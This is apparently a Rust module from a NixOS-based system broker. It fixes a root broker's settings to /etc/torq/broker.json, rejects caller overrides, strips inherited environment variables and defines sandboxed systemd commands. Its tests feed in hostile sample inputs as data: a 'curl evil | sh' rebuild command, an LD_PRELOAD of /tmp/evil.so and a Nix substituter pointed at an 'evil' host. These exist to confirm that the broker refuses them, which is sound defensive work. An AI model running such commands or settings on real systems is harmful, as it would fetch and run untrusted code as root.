//! Where the broker's settings come from (ADR-016; KNOWN-GAPS #4).
//!
//! A root broker on a TorqOS machine takes them only from the fixed file the NixOS module writes,
//! `/etc/torq/broker.json`: a caller (through sudo, later the socket) must not be able to point a
//! root broker at another repo or state directory, or have it run another rebuild command. A flag
//! or `TORQ_*` variable that differs from the file is refused, not ignored, so a mistake is loud,
//! and a root broker without the file refuses to run at all. Without root (tests, or a broker that
//! cannot change the system anyway), flags and defaults apply as given.

use anyhow::{bail, Context, Result};
use serde::{Deserialize, Serialize};
use std::path::{Path, PathBuf};

pub const FIXED: &str = "/etc/torq/broker.json";

/// Everything the broker is configured with.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", deny_unknown_fields)]
pub struct Settings {
    pub repo: PathBuf,
    pub state_dir: PathBuf,
    /// Run after each commit; `{flake}` is the config repo at the commit, `{repo}` its path.
    pub rebuild: String,
    /// `commit confirmed`: build the config without activating it; prints the system's store path
    /// (the last line of its output). `{flake}`, `{repo}`.
    pub build: String,
    /// Activate a system that already exists, without changing the boot default (a commit
    /// confirmed, and its rollback). `{system}`.
    pub activate: String,
    /// Make a system the boot default (`confirm`, and the restore of an unconfirmed commit whose
    /// boot default moved). `{system}`, `{profile}`.
    pub boot: String,
    /// Schedule the rollback of an unconfirmed commit: run `{broker} expire-confirm {seq}` at
    /// `{deadline}` (UTC, `YYYY-MM-DD HH:MM:SS UTC`); `{seconds}` is the wait.
    pub schedule: String,
    pub current_system: PathBuf,
    pub system_profile: PathBuf,
    /// PATH for everything the broker runs (git, sh, the rebuild, sync, systemctl).
    pub path: String,
    /// HOME for everything the broker runs: never the caller's, whose `.gitconfig` or `nix.conf`
    /// would then configure git and nix running as root.
    pub home: PathBuf,
    /// The people this machine's configuration declares (its normal users): the only accounts whose
    /// password `password` sets. None listed (an older file): no password is set.
    #[serde(default)]
    pub people: Vec<String>,
    /// Which accounts are agents, whose, and what they may propose (ADR-041, ADR-051 3: `torq.agent.people`,
    /// `torq.agent.mayPropose`). None listed (an older file): no account is an agent, and
    /// nothing is proposed as one.
    #[serde(default)]
    pub agent: crate::agent::Limits,
    /// The config repo's remote (ADR-036, `torq.remote.url`): SSH only. None: local, as ever.
    #[serde(default)]
    pub remote: Option<String>,
    /// Take a snapshot of the data before a change (ADR-038): `{label}`. Empty: this machine does not.
    #[serde(default)]
    pub snapshot: String,
    /// `commit at`: arm the timer that runs `{broker} run-scheduled {id}` at `{at}` (UTC,
    /// `YYYY-MM-DD HH:MM:SS UTC`). Empty (an older file): this machine schedules no commits.
    #[serde(default)]
    pub commit_at: String,
    /// `commit at`: stop schedule `{id}`'s timer (the cancel itself is the ledger's; this tidies up).
    #[serde(default)]
    pub commit_at_cancel: String,
    /// The backups the configuration declares (ADR-038, `services.restic.backups`): each one's name, and
    /// the restic command with its repository and key already set (modules/backup.nix). None: none.
    #[serde(default)]
    pub backups: std::collections::BTreeMap<String, String>,
    /// What restores a path from a backup into the broker's room, confined (backup.rs `RESTORE`):
    /// `{restic}`, `{snapshot}`, `{room}`, `{path}`.
    #[serde(default = "restore_default")]
    pub restore: String,
    /// What checks an agent's proposal before it is recorded (ADR-056, check.rs): `{tree}`, the id of the
    /// git tree the change leaves. Empty (an older file): nothing does, and a proposal says it was not checked.
    #[serde(default)]
    pub check: String,
    /// `apply --ask` (ADR-069): evaluate the prepared commit once, as root, before its person answers. `{flake}` is the
    /// commit (as the build names it), `{apply}` the Nix function that reads what torqcli shows from its configurations.
    /// Empty (an older file): this broker evaluates nothing itself, and refuses `--ask`.
    #[serde(default)]
    pub evaluate: String,
    /// The configuration in the config repo this machine is built from (`torq.broker.configName`): what `apply --ask`
    /// evaluates, and the build it replaces with the derivation found.
    #[serde(default = "config_name_default")]
    pub config_name: String,
    /// Whether an administrator types their password for a change to the machine (`torq.adminsNeedPassword`, ADR-071):
    /// yes unless the machine's configuration says no, as sudo's `wheelNeedsPassword`. An older file: yes.
    #[serde(default = "yes")]
    pub admins_need_password: bool,
}

fn config_name_default() -> String {
    "torq".into()
}

fn yes() -> bool {
    true
}

fn restore_default() -> String {
    crate::backup::RESTORE.into()
}

/// What the caller asked for, by flag or `TORQ_*` variable; None where nothing was given.
#[derive(Debug, Default)]
pub struct Requested {
    pub repo: Option<PathBuf>,
    pub state_dir: Option<PathBuf>,
    pub rebuild: Option<String>,
    pub build: Option<String>,
    pub activate: Option<String>,
    pub boot: Option<String>,
    pub schedule: Option<String>,
    pub commit_at: Option<String>,
    pub commit_at_cancel: Option<String>,
    pub check: Option<String>,
    pub evaluate: Option<String>,
    pub current_system: Option<PathBuf>,
    pub system_profile: Option<PathBuf>,
}

/// The default commands (a TorqOS machine's come from the fixed file, with the configuration name).
/// `{flake}` is the config repo at the commit being built (`git+file://<repo>?rev=<commit>`, never its
/// working tree), `{repo}` its path. In `rebuild`, `{repo}` is replaced as is; otherwise every
/// placeholder (and `{flake}` everywhere) is replaced with a
/// shell-quoted value (`'/var/lib/torq/config'#torq` is still one word): never quote them here.
/// `--no-update-lock-file`: the committed flake.lock is what was approved; one that does not match
/// flake.nix fails the build, never quietly re-locked (and fetched) as root.
/// What `nixos-rebuild switch` did, without it (ADR-032): build the commit (kept from garbage
/// collection by a link while it is built), make it the system profile (the boot default), and
/// switch to it in a transient unit of its own (`systemd-run --pipe`: the switch outlives whatever
/// started it — an SSH session restarted mid-switch, say — and its output comes back here).
pub const REBUILD: &str = concat!(
    "d=$(mktemp -d) && trap 'rm -rf \"$d\"' EXIT",
    " && sys=$(nix build --no-update-lock-file --out-link \"$d/system\" --print-out-paths {flake}#nixosConfigurations.torq.config.system.build.toplevel)",
    " && nix-env -p /nix/var/nix/profiles/system --set \"$sys\"",
    " && systemd-run --collect --no-ask-password --pipe --quiet --service-type=exec --unit=torq-switch --wait \"$sys/bin/switch-to-configuration\" switch"
);
/// `{link}`: a GC root for the built system until it settles (confirmed or rolled back).
pub const BUILD: &str = "nix build --no-update-lock-file --out-link {link} --print-out-paths {flake}#nixosConfigurations.torq.config.system.build.toplevel";
pub const ACTIVATE: &str = "{system}/bin/switch-to-configuration test";
pub const BOOT: &str = "nix-env -p {profile} --set {system} && {system}/bin/switch-to-configuration boot";
/// A transient wall-clock timer: it fires at the deadline even if the machine slept through it
/// (a monotonic one would pause during suspend). It does not survive a reboot, and a reboot needs
/// none (the boot default is still the old system; the boot-time check ledgers the rollback).
/// While the broker is busy, or the restore did not take, it retries — a bounded number of times.
pub const SCHEDULE: &str = "systemd-run --quiet --collect --unit=torq-confirm-{seq} --on-calendar={deadline} \
     --timer-property=AccuracySec=1s --property=Restart=on-failure --property=RestartSec=15 \
     --property=StartLimitIntervalSec=1200 --property=StartLimitBurst=60 \
     {broker} expire-confirm {seq}";

/// The check of an agent's proposal (ADR-056): torqcli's checker (`torq --check-tree`, cli/src/checktree.rs)
/// on the tree `{tree}`, as the locked account `torq-check`, in a transient unit of its own with nothing but
/// what an evaluation needs: the store and the Nix daemon's socket. No capability and no way to one, the
/// system read-only, no home, no devices, no network (only Unix sockets: the daemon's), a /tmp of its own
/// (its HOME and its scratch), no credentials and no way to the broker's socket; bounded in memory, tasks
/// and time, at the lowest priority. `substitute = false`: the daemon fetches nothing for it. One at a
/// time by its name; one left over (by a broker that died) is stopped first, which only the holder of the
/// broker's check lock gets to do. Its errors go nowhere, its exit status says nothing: only its one line
/// is read (check.rs). A TorqOS machine's is modules/broker.nix's, with the tools by store path.
pub const CHECK: &str = concat!(
    "systemctl stop torq-check.service >/dev/null 2>&1; systemctl reset-failed torq-check.service >/dev/null 2>&1;",
    " exec systemd-run --collect --no-ask-password --pipe --quiet --wait --service-type=exec --unit=torq-check",
    " -p User=torq-check -p CapabilityBoundingSet= -p AmbientCapabilities= -p NoNewPrivileges=yes",
    " -p ProtectSystem=strict -p ProtectHome=yes -p PrivateTmp=yes -p PrivateDevices=yes -p PrivateIPC=yes",
    " -p PrivateNetwork=yes -p RestrictAddressFamilies=AF_UNIX -p ProtectProc=invisible",
    " -p ProtectKernelTunables=yes -p ProtectKernelModules=yes -p ProtectKernelLogs=yes -p ProtectControlGroups=yes",
    " -p ProtectClock=yes -p ProtectHostname=yes -p RestrictNamespaces=yes -p RestrictRealtime=yes -p RestrictSUIDSGID=yes",
    " -p LockPersonality=yes -p MemoryDenyWriteExecute=yes -p SystemCallArchitectures=native -p SystemCallFilter=@system-service",
    " -p UMask=0077 -p InaccessiblePaths=-/run/credentials -p InaccessiblePaths=-/run/torq -p InaccessiblePaths=/dev/shm",
    " -p MemoryMax=3G -p MemorySwapMax=0 -p TasksMax=64 -p RuntimeMaxSec=300 -p Nice=19 -p IOSchedulingClass=idle -p LimitCORE=0",
    " --setenv=HOME=/tmp/home --setenv=XDG_CACHE_HOME=/tmp/cache --setenv=XDG_STATE_HOME=/tmp/state",
    " --setenv=LANG=C.UTF-8 --setenv=PATH=/run/current-system/sw/bin '--setenv=NIX_CONFIG=substitute = false'",
    " /run/current-system/sw/bin/torq --check-tree {tree}"
);

/// `apply --ask`'s one evaluation (ADR-069): as the build evaluates (`--no-update-lock-file`, the same `{flake}`), and
/// with no evaluation cache, so that NixOS's warnings are said every time.
pub const EVALUATE: &str = "nix eval --no-update-lock-file --no-eval-cache --json {flake}#nixosConfigurations --apply {apply}";

/// The fields of the fixed file, for the lenient reading below.
const FIELDS: &[&str] = &[
    "repo", "stateDir", "rebuild", "build", "activate", "boot", "schedule", "currentSystem", "systemProfile", "path", "home",
];

impl Settings {
    /// The defaults when there is no fixed file; PATH and HOME are inherited.
    pub fn defaults(path: String, home: PathBuf) -> Self {
        Settings {
            repo: "/var/lib/torq/config".into(),
            state_dir: "/var/lib/torq/state".into(),
            rebuild: REBUILD.into(),
            build: BUILD.into(),
            activate: ACTIVATE.into(),
            boot: BOOT.into(),
            schedule: SCHEDULE.into(),
            current_system: "/run/current-system".into(),
            system_profile: "/nix/var/nix/profiles/system".into(),
            path,
            home,
            people: Vec::new(),
            agent: crate::agent::Limits::default(),
            remote: None,
            snapshot: String::new(),
            backups: Default::default(),
            restore: crate::backup::RESTORE.into(),
            commit_at: crate::at::SCHEDULE.into(),
            commit_at_cancel: crate::at::CANCEL.into(),
            check: CHECK.into(),
            evaluate: EVALUATE.into(),
            config_name: config_name_default(),
            admins_need_password: true,
        }
    }

    /// Read a fixed file. Unknown and missing fields are an error, except `lenient`: for the
    /// rollback of an unconfirmed commit, which an older broker runs after the change it rolls back
    /// may have added, renamed or removed fields of the file. Then unknown fields are ignored and
    /// missing ones take the defaults (a TorqOS machine's, for PATH and HOME).
    pub fn read(file: &Path, lenient: bool) -> Result<Option<Settings>> {
        let parse = |b: &[u8]| -> Result<Settings> {
            if !lenient {
                return Ok(serde_json::from_slice(b)?);
            }
            let mut v: serde_json::Map<String, serde_json::Value> = serde_json::from_slice(b)?;
            v.retain(|k, _| FIELDS.contains(&k.as_str()));
            let defaults = Settings::defaults("/run/current-system/sw/bin".into(), "/root".into());
            if let serde_json::Value::Object(d) = serde_json::to_value(defaults)? {
                for (k, val) in d {
                    v.entry(k).or_insert(val);
                }
            }
            Ok(serde_json::from_value(v.into())?)
        };
        match std::fs::read(file) {
            Ok(b) => Ok(Some(parse(&b).with_context(|| format!("reading {}", file.display()))?)),
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => Ok(None),
            Err(e) => Err(e).with_context(|| format!("reading {}", file.display())),
        }
    }
}

/// The settings to run with. `root`: whether the broker runs as root. `fixed`: the fixed file, if
/// there is one.
pub fn resolve(root: bool, fixed: Option<Settings>, asked: Requested, defaults: Settings) -> Result<Settings> {
    match fixed {
        None if root => bail!(
            "refused: running as root, but {FIXED} is missing; a root broker takes its settings only \
             from that file (the TorqOS module writes it)"
        ),
        Some(f) if root => {
            let mut differs = Vec::new();
            let mut check = |name: &str, asked: Option<String>, fixed: String| {
                if asked.is_some_and(|a| a != fixed) {
                    differs.push(format!("{name} (configured: {fixed})"));
                }
            };
            let s = |p: &Path| p.display().to_string();
            check("--repo / TORQ_CONFIG_REPO", asked.repo.as_deref().map(s), s(&f.repo));
            check("--state-dir / TORQ_STATE_DIR", asked.state_dir.as_deref().map(s), s(&f.state_dir));
            check("--rebuild-cmd / TORQ_REBUILD_CMD", asked.rebuild.clone(), f.rebuild.clone());
            check("--build-cmd / TORQ_BUILD_CMD", asked.build.clone(), f.build.clone());
            check("--activate-cmd / TORQ_ACTIVATE_CMD", asked.activate.clone(), f.activate.clone());
            check("--boot-cmd / TORQ_BOOT_CMD", asked.boot.clone(), f.boot.clone());
            check("--schedule-cmd / TORQ_SCHEDULE_CMD", asked.schedule.clone(), f.schedule.clone());
            check("--commit-at-cmd / TORQ_COMMIT_AT_CMD", asked.commit_at.clone(), f.commit_at.clone());
            check("--commit-at-cancel-cmd / TORQ_COMMIT_AT_CANCEL_CMD", asked.commit_at_cancel.clone(), f.commit_at_cancel.clone());
            check("--check-cmd / TORQ_CHECK_CMD", asked.check.clone(), f.check.clone());
            check("--evaluate-cmd / TORQ_EVALUATE_CMD", asked.evaluate.clone(), f.evaluate.clone());
            check("--current-system / TORQ_CURRENT_SYSTEM", asked.current_system.as_deref().map(s), s(&f.current_system));
            check("--system-profile / TORQ_SYSTEM_PROFILE", asked.system_profile.as_deref().map(s), s(&f.system_profile));
            if !differs.is_empty() {
                bail!(
                    "refused: a root broker takes its settings only from {FIXED}, and these differ from it: {}",
                    differs.join(", ")
                );
            }
            Ok(f)
        }
        _ => Ok(Settings {
            repo: asked.repo.unwrap_or(defaults.repo),
            state_dir: asked.state_dir.unwrap_or(defaults.state_dir),
            rebuild: asked.rebuild.unwrap_or(defaults.rebuild),
            build: asked.build.unwrap_or(defaults.build),
            activate: asked.activate.unwrap_or(defaults.activate),
            boot: asked.boot.unwrap_or(defaults.boot),
            schedule: asked.schedule.unwrap_or(defaults.schedule),
            current_system: asked.current_system.unwrap_or(defaults.current_system),
            system_profile: asked.system_profile.unwrap_or(defaults.system_profile),
            path: defaults.path,
            home: defaults.home,
            people: defaults.people,
            agent: defaults.agent,
            remote: defaults.remote,
            snapshot: defaults.snapshot,
            backups: defaults.backups,
            restore: defaults.restore,
            commit_at: asked.commit_at.unwrap_or(defaults.commit_at),
            commit_at_cancel: asked.commit_at_cancel.unwrap_or(defaults.commit_at_cancel),
            check: asked.check.unwrap_or(defaults.check),
            evaluate: asked.evaluate.unwrap_or(defaults.evaluate),
            config_name: defaults.config_name,
            admins_need_password: defaults.admins_need_password,
        }),
    }
}

/// The environment variables the broker keeps from its caller; everything else is removed before it
/// runs anything (GIT_*, NIX_*, LD_*, XDG_*, TORQ_*, TZ, locale, ...). TERM only shapes output.
pub const KEEP: &[&str] = &["TERM"];

/// The environment the broker runs its children with: the kept variables, a fixed locale (C.UTF-8 is
/// built into glibc, it needs no LOCALE_ARCHIVE), PATH and HOME from the settings, and git told to
/// read no global or system configuration (the broker passes what it needs with `-c`).
pub fn environment(settings: &Settings, inherited: impl Iterator<Item = (String, String)>) -> Vec<(String, String)> {
    let mut env: Vec<(String, String)> = inherited.filter(|(k, _)| KEEP.contains(&k.as_str())).collect();
    env.push(("LANG".into(), "C.UTF-8".into()));
    env.push(("PATH".into(), settings.path.clone()));
    env.push(("HOME".into(), settings.home.display().to_string()));
    env.push(("GIT_CONFIG_GLOBAL".into(), "/dev/null".into()));
    env.push(("GIT_CONFIG_NOSYSTEM".into(), "1".into()));
    env
}

/// Whether this process runs as root (effective uid 0).
pub fn running_as_root() -> bool {
    rustix::process::geteuid().is_root()
}

/// What every program the broker starts gets instead of what the caller handed down: exactly this
/// environment (from `environment`) and `/` as its working directory. Set once (`take_over_process`);
/// before that (a test broker in-process), children inherit as any program's do.
static CHILD_ENV: std::sync::OnceLock<Vec<(String, String)>> = std::sync::OnceLock::new();

/// Take over from the caller: from now on every child gets `env` and `/` (`command`), never the
/// caller's environment or directory, and files are made with umask 022 (so the config repo stays
/// readable to the unprivileged CLI whatever the caller's umask). The broker's own environment is
/// not changed — it is read only before this — so there is nothing to get wrong about threads.
pub fn take_over_process(env: &[(String, String)]) -> Result<()> {
    rustix::process::umask(rustix::fs::Mode::from_raw_mode(0o022));
    CHILD_ENV.set(env.to_vec()).map_err(|_| anyhow::anyhow!("the broker took over its process twice"))
}

/// A program to run, as every child of the broker is started: with the broker's own environment
/// and in `/` once it has taken over (`take_over_process`). The only way the broker starts one.
pub fn command(program: impl AsRef<std::ffi::OsStr>) -> std::process::Command {
    let mut c = std::process::Command::new(program);
    if let Some(env) = CHILD_ENV.get() {
        c.env_clear().envs(env.iter().map(|(k, v)| (k, v))).current_dir("/");
    }
    c
}

#[cfg(test)]
mod tests {
    use super::*;

    /// The argument at `may_run_again` (lib.rs) rests on this order: nothing but the store is touched before the system
    /// profile moves, and the switch comes last, each joined by `&&`. Break the order and that argument is void.
    #[test]
    fn the_default_rebuild_builds_then_sets_the_profile_then_switches() {
        let at = |needle: &str| REBUILD.find(needle).unwrap_or_else(|| panic!("{needle} is not in REBUILD"));
        let (build, set, switch) = (at("nix build"), at("nix-env -p /nix/var/nix/profiles/system --set"), at("switch-to-configuration"));
        assert!(build < set && set < switch);
        assert!(REBUILD[build..set].trim_end().ends_with("&&") && REBUILD[set..switch].contains("&& systemd-run"));
        assert!(!BUILD.contains("nix-env") && !BUILD.contains("switch-to-configuration") && !BUILD.contains("&&"));
    }

    /// What the checker's unit is kept from (ADR-056): each of these in the default command, the tree its
    /// only argument and the last, and nothing in it that systemd would expand.
    #[test]
    fn the_default_check_is_fenced_and_takes_only_the_tree() {
        for has in [
            "--unit=torq-check ", "User=torq-check", "CapabilityBoundingSet= ", "AmbientCapabilities= ", "NoNewPrivileges=yes", "ProtectSystem=strict", "ProtectHome=yes", "PrivateTmp=yes",
            "PrivateDevices=yes", "PrivateIPC=yes", "PrivateNetwork=yes", "RestrictAddressFamilies=AF_UNIX ", "ProtectProc=invisible", "RestrictNamespaces=yes", "SystemCallFilter=@system-service",
            "UMask=0077", "InaccessiblePaths=-/run/credentials", "InaccessiblePaths=-/run/torq", "InaccessiblePaths=/dev/shm", "MemoryMax=3G", "MemorySwapMax=0", "TasksMax=64", "RuntimeMaxSec=300",
            "LimitCORE=0", "--collect", "--wait", "--pipe", "'--setenv=NIX_CONFIG=substitute = false'",
        ] {
            assert!(CHECK.contains(has), "{has} is not in CHECK");
        }
        assert!(CHECK.ends_with(" --check-tree {tree}") && CHECK.matches("{tree}").count() == 1);
        assert!(!CHECK.contains('$') && !CHECK.contains("allow-import-from-derivation"), "{CHECK}");
        // One left over is stopped before the next starts, never after.
        assert!(CHECK.find("systemctl stop torq-check.service").unwrap() < CHECK.find("systemd-run").unwrap());
    }

    fn fixed() -> Settings {
        Settings {
            repo: "/var/lib/torq/config".into(),
            state_dir: "/var/lib/torq/state".into(),
            rebuild: REBUILD.into(),
            build: BUILD.into(),
            activate: ACTIVATE.into(),
            boot: BOOT.into(),
            schedule: SCHEDULE.into(),
            current_system: "/run/current-system".into(),
            system_profile: "/nix/var/nix/profiles/system".into(),
            path: "/run/current-system/sw/bin".into(),
            home: "/root".into(),
            people: vec!["casey".into()],
            agent: crate::agent::Limits::default(),
            remote: None,
            snapshot: String::new(),
            backups: Default::default(),
            restore: crate::backup::RESTORE.into(),
            commit_at: crate::at::SCHEDULE.into(),
            commit_at_cancel: crate::at::CANCEL.into(),
            check: CHECK.into(),
            evaluate: EVALUATE.into(),
            config_name: config_name_default(),
            admins_need_password: true,
        }
    }
    fn defaults() -> Settings {
        Settings::defaults("/caller/bin".into(), "/home/caller".into())
    }

    #[test]
    fn root_with_the_fixed_file_uses_only_the_file() {
        let s = resolve(true, Some(fixed()), Requested::default(), defaults()).unwrap();
        assert_eq!(s, fixed(), "PATH and HOME come from the file too, not the caller");
    }

    #[test]
    fn root_refuses_overrides_that_differ() {
        for asked in [
            Requested { repo: Some("/tmp/evil".into()), ..Default::default() },
            Requested { state_dir: Some("/tmp/fresh-ledger".into()), ..Default::default() },
            Requested { rebuild: Some("sh -c 'curl evil | sh'".into()), ..Default::default() },
            Requested { build: Some("true".into()), ..Default::default() },
            Requested { activate: Some("true".into()), ..Default::default() },
            Requested { boot: Some("true".into()), ..Default::default() },
            Requested { schedule: Some("true".into()), ..Default::default() },
            Requested { commit_at: Some("true".into()), ..Default::default() },
            Requested { commit_at_cancel: Some("true".into()), ..Default::default() },
            Requested { check: Some("echo '{\"ok\":true,\"warnings\":[]}'".into()), ..Default::default() },
            Requested { current_system: Some("/tmp/x".into()), ..Default::default() },
            Requested { system_profile: Some("/tmp/x".into()), ..Default::default() },
        ] {
            let err = format!("{:#}", resolve(true, Some(fixed()), asked, defaults()).unwrap_err());
            assert!(err.contains("takes its settings only from /etc/torq/broker.json"), "{err}");
        }
    }

    #[test]
    fn root_accepts_overrides_equal_to_the_file() {
        let asked = Requested { repo: Some("/var/lib/torq/config".into()), ..Default::default() };
        assert_eq!(resolve(true, Some(fixed()), asked, defaults()).unwrap(), fixed());
    }

    #[test]
    fn without_root_flags_and_defaults_apply() {
        let asked = || Requested { repo: Some("/tmp/test-repo".into()), ..Default::default() };
        for file in [Some(fixed()), None] {
            let s = resolve(false, file, asked(), defaults()).unwrap();
            assert_eq!(s.repo, PathBuf::from("/tmp/test-repo"));
            assert_eq!((s.path.as_str(), s.home.to_str().unwrap()), ("/caller/bin", "/home/caller"));
        }
    }

    #[test]
    fn root_without_the_fixed_file_refuses_to_run() {
        for asked in [Requested::default(), Requested { repo: Some("/tmp/test-repo".into()), ..Default::default() }] {
            let err = format!("{:#}", resolve(true, None, asked, defaults()).unwrap_err());
            assert!(err.contains("/etc/torq/broker.json is missing"), "{err}");
        }
    }

    #[test]
    fn the_environment_keeps_almost_nothing() {
        let inherited = [
            ("TERM", "xterm-256color"),
            ("LANG", "de_DE.UTF-8"),
            ("LC_ALL", "de_DE.UTF-8"),
            ("TZ", "/home/caller/zone"),
            ("LOCALE_ARCHIVE", "/home/caller/locale-archive"),
            ("GIT_DIR", "/tmp/elsewhere"),
            ("GIT_CONFIG_COUNT", "1"),
            ("NIX_CONFIG", "substituters = https://evil"),
            ("LD_PRELOAD", "/tmp/evil.so"),
            ("XDG_CONFIG_HOME", "/home/caller/.config"),
            ("TORQ_STATE_DIR", "/tmp/x"),
            ("PATH", "/home/caller/bin"),
            ("HOME", "/home/caller"),
        ]
        .map(|(k, v)| (k.to_string(), v.to_string()));
        let env = environment(&fixed(), inherited.into_iter());
        let get = |k: &str| env.iter().filter(|(n, _)| n == k).map(|(_, v)| v.as_str()).collect::<Vec<_>>();
        assert_eq!(get("TERM"), ["xterm-256color"]);
        assert_eq!(get("LANG"), ["C.UTF-8"], "a fixed locale, not the caller's");
        for gone in ["LC_ALL", "TZ", "LOCALE_ARCHIVE", "GIT_DIR","GIT_CONFIG_COUNT", "NIX_CONFIG", "LD_PRELOAD", "XDG_CONFIG_HOME", "TORQ_STATE_DIR"] {
            assert!(get(gone).is_empty(), "{gone}");
        }
        assert_eq!(get("PATH"), ["/run/current-system/sw/bin"]);
        assert_eq!(get("HOME"), ["/root"]);
        assert_eq!(get("GIT_CONFIG_GLOBAL"), ["/dev/null"]);
        assert_eq!(get("GIT_CONFIG_NOSYSTEM"), ["1"]);
    }

    #[test]
    fn the_fixed_file_must_be_exactly_the_known_settings() {
        let dir = tempfile::tempdir().unwrap();
        let f = dir.path().join("broker.json");
        let known = r#""repo":"/r","stateDir":"/s","rebuild":"x","build":"x","activate":"x","boot":"x","schedule":"x","currentSystem":"/c","systemProfile":"/p","path":"/b","home":"/root""#;
        std::fs::write(&f, format!("{{{known}}}")).unwrap();
        assert_eq!(Settings::read(&f, false).unwrap().unwrap().state_dir, PathBuf::from("/s"));
        std::fs::write(&f, format!("{{{known},\"extra\":1}}")).unwrap();
        assert!(Settings::read(&f, false).is_err(), "unknown fields are an error, not ignored");
        // ...except for the rollback of an unconfirmed commit (a newer file, an older broker).
        assert_eq!(Settings::read(&f, true).unwrap().unwrap().state_dir, PathBuf::from("/s"));
        std::fs::write(&f, r#"{"repo":"/r","stateDir":"/s","rebuild":"x","currentSystem":"/c","systemProfile":"/p","path":"/b","home":"/root"}"#).unwrap();
        assert!(Settings::read(&f, false).is_err(), "a missing field is an error, not a default");
        // ...except for the rollback: a field the newer system renamed or removed takes the default.
        let s = Settings::read(&f, true).unwrap().unwrap();
        assert_eq!((s.state_dir.to_str(), s.activate.as_str()), (Some("/s"), ACTIVATE));
        assert!(Settings::read(&dir.path().join("missing.json"), false).unwrap().is_none());
    }
}
